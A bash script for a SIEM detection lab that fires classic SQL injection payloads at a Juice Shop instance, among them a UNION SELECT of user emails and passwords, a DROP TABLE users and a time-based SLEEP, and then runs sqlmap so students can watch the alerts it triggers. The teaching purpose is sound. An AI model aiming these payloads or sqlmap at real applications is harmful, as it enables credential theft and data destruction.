#!/bin/bash
# SIEM lab attack #2 — SQL injection against Juice Shop via nginx on web-server.
#
# Phase 1 is a fast, deterministic burst of classic SQLi payloads against the
# /rest/product/search endpoint (always generates matching nginx access-log
# entries). Phase 2 runs sqlmap for students who want the "real tooling"
# experience (it can take a few minutes; press Ctrl+C to skip).
set -u
TARGET="${1:-web-server}"
BASE="http://${TARGET}/rest/products/search?q="

echo "[sqli] phase 1: payload burst against ${BASE}<payload>"
for p in \
    "1'" \
    "1'%20OR%201=1--" \
    "1'%20UNION%20SELECT%20NULL--" \
    "1'%20UNION%20SELECT%20id,email,password%20FROM%20Users--" \
    "1';%20DROP%20TABLE%20users;--" \
    "%27%20OR%20%271%27%3D%271" \
    "1'%20AND%20SLEEP(3)--" ; do
    code=$(curl -s -o /dev/null -w '%{http_code}' "${BASE}${p}")
    echo "[sqli]   payload: ${p}  -> HTTP ${code}"
done

echo "[sqli] phase 2: sqlmap (batch mode). Ctrl+C to skip."
# Kept deliberately light (default --level=1/--risk=1, 2 threads): the shop
# answers every malformed query with a 500 error, so a deep scan floods the
# alert view with thousands of "web server 500 error" alerts that bury the
# interesting SQLi alerts.
sqlmap -u "http://${TARGET}/rest/products/search?q=1" \
    --batch --threads=2 --time-sec=2 --timeout=15 --retries=1 2>&1 | tail -n 60
echo "[sqli] done."
